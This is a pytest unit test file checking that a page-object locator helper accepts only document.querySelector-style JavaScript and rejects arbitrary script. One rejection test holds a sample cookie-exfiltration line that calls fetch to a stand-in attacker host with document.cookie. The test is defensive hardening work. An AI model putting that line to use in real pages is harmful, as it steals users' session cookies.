"""Unit coverage for advanced BasePage locator handling."""

from __future__ import annotations

import pytest

from pages.base_page import BasePage, LocatorToken


class FakePage:
    def __init__(self, evaluate_result: bool = True) -> None:
        self.evaluate_result = evaluate_result
        self.evaluate_calls: list[tuple[str, dict[str, str]]] = []

    def evaluate(self, script: str, payload: dict[str, str]) -> bool:
        self.evaluate_calls.append((script, payload))
        return self.evaluate_result


def test_js_locator_accepts_document_query_selector_without_eval() -> None:
    page = FakePage()
    base_page = BasePage(page)  # type: ignore[arg-type]

    token = base_page._materialize_js_hook_if_needed(
        LocatorToken(strategy="js", value="document.querySelector('button[data-action=\"login\"]')")
    )

    assert token.strategy == "css"
    assert token.value.startswith("[data-js-hook-id='")
    assert len(page.evaluate_calls) == 1
    script, payload = page.evaluate_calls[0]
    assert "eval(" not in script
    assert payload["selector"] == 'button[data-action="login"]'
    assert "expr" not in payload


def test_js_locator_accepts_query_selector_all_form() -> None:
    page = FakePage()
    base_page = BasePage(page)  # type: ignore[arg-type]

    base_page._materialize_js_hook_if_needed(
        LocatorToken(strategy="js", value='document.querySelectorAll(".primary-action")')
    )

    _, payload = page.evaluate_calls[0]
    assert payload["selector"] == ".primary-action"


def test_js_locator_rejects_arbitrary_script_before_browser_evaluation() -> None:
    page = FakePage()
    base_page = BasePage(page)  # type: ignore[arg-type]

    with pytest.raises(ValueError, match="supports only document.querySelector"):
        base_page._materialize_js_hook_if_needed(
            LocatorToken(strategy="js", value="fetch('https://attacker.example/steal?c=' + document.cookie)")
        )

    assert page.evaluate_calls == []
